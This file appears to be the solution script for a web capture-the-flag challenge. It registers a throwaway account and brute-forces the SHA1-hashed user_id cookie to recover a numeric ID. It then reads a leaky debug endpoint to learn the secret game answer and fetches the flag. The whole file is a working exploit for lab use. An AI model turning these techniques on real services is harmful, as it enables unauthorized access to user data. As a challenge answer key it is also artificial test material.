import requests
import sys
import random
from bs4 import BeautifulSoup
import string
import hashlib


# To print in different colors in the terminal 
RED = '\033[91m'
GREEN = '\033[92m'
ENDC = '\033[0m'

def random_string(length=8):
  '''Generates a random string of the specified length.'''
  characters = string.ascii_letters + string.digits  # Combine letters and digits
  return ''.join(random.choice(characters) for _ in range(length))

def md5_hash_password(input_string):
  combined_string = input_string + 'c0rg0'
  encoded_string = combined_string.encode('utf-8')  # Encode the string to bytes
  md5_hash = hashlib.md5(encoded_string).hexdigest()
  return md5_hash

def setup_new_user():
    username = random_string()
    password = md5_hash_password(username)
    return username, password 

def register(session, url):
    username, password = setup_new_user()
    regParam = {'username':username,'password':password,'confirm':password,'submit':'Register'}
    response = session.post(url + '/register', data=regParam)
    return response, username, password

def login(session, url, username, password):
    loginParam = {'username':username,'password':password,'submit':'Login'}
    response = session.post(url + '/login', data=loginParam, allow_redirects=False)
    if response.status_code not in (200, 302, 303):
        print(RED + f'Login failed for user: {username}. Problem with the server?' + ENDC)
        exit()
    user_id_hash = response.cookies.get('user_id') or session.cookies.get('user_id')
    if response.is_redirect:
        location = response.headers.get('Location', '/home')
        if location.startswith('/'):
            location = url + location
        session.get(location)
    print(GREEN + f'Successfully logged in as user: {username}' + ENDC)
    return user_id_hash

def recover_user_id(user_id_hash, upper_bound=100000):
    for user_id in range(1, upper_bound + 1):
        if hashlib.sha1(str(user_id).encode('utf-8')).hexdigest() == user_id_hash:
            return user_id
    print(RED + f'Could not recover a numeric user ID from cookie hash within 1..{upper_bound}.' + ENDC)
    exit()

def home(session, url):
    response = session.get(url + '/home')
    if response.status_code != 200:
        print(RED + f'Could not fetch homepage, likely problem with server.' + ENDC)
        exit()
    print(GREEN + f'Successfully fetched Homepage' + ENDC)
    return response

def check_error(response):
    if response.status_code != 200:
        print(RED + f'Registration did not return 200. Problem with server.' + ENDC)
        exit()
    soup = BeautifulSoup(response.text, 'html.parser')
    error_ul = soup.find('ul', class_='error')
    if not error_ul:
        return True 
    error_message = error_ul.find('li').text.strip()
    print(RED + f"Error message: {error_message}" +ENDC)
    return False 

def get_debug_state(session, url, user_id):
    response = session.get(f'{url}/debug/game-state?user_id={user_id}')
    if response.status_code != 200:
        print(RED + f'Could not fetch debug state, status {response.status_code}.' + ENDC)
        exit()
    try:
        return response.json()
    except ValueError:
        print(RED + 'Debug endpoint did not return JSON.' + ENDC)
        print(response.text)
        exit()

def submit_guess(session, url, character_name):
    response = session.get(f'{url}/guess?guess={character_name}')
    if response.status_code != 200:
        print(RED + f'Guess request failed with status {response.status_code}.' + ENDC)
        exit()

def extract_flag(html_response):
    soup = BeautifulSoup(html_response, 'html.parser')
    flag_div = soup.find('div', class_='flag')
    if not flag_div:
        print(RED + 'Flag container not found on page.' + ENDC)
        exit()
    flag_text = flag_div.get_text(strip=True)
    if not flag_text:
        print(RED + 'Flag text not found.' + ENDC)
        exit()
    return flag_text
            

def main():
    if len(sys.argv) != 2:
        print('Please specify challenge URL')
        print('python3 solution.py <challenge-url>')
        print('E.g, python3 solution.py http://127.0.0.1:8000')
        exit()
    url = sys.argv[1]
    # Set-up your main user
    with requests.Session() as session:
        while True:
            response, username, password = register(session, url)
            if check_error(response):
                print(GREEN + f'Successfully registered user: {username}' + ENDC)
                break  # Exit the loop on success
            else:
                print(RED + f'Retrying registration' + ENDC)
        user_id_hash = login(session, url, username, password)
        home(session, url)
        if not user_id_hash:
            user_id_hash = session.cookies.get('user_id')
        if not user_id_hash:
            print(RED + 'User ID cookie not found after login. Login likely failed.' + ENDC)
            exit()
        user_id = recover_user_id(user_id_hash)
        print(GREEN + f'Recovered numeric user ID: {user_id}' + ENDC)
        print(GREEN + f'Leaking debug data via /debug/game-state?user_id={user_id}' + ENDC)
        debug_state = get_debug_state(session, url, user_id)
        character_name = debug_state.get('character_name')
        if not character_name:
            print(RED + 'Character name missing from debug response.' + ENDC)
            exit()
        print(GREEN + f'Guessing character: {character_name}' + ENDC)
        submit_guess(session, url, character_name)
        response = home(session, url)
        flag_text = extract_flag(response.text)
        print(GREEN + f'Here is the flag: {flag_text}' + ENDC)

if __name__ == "__main__":
    main()
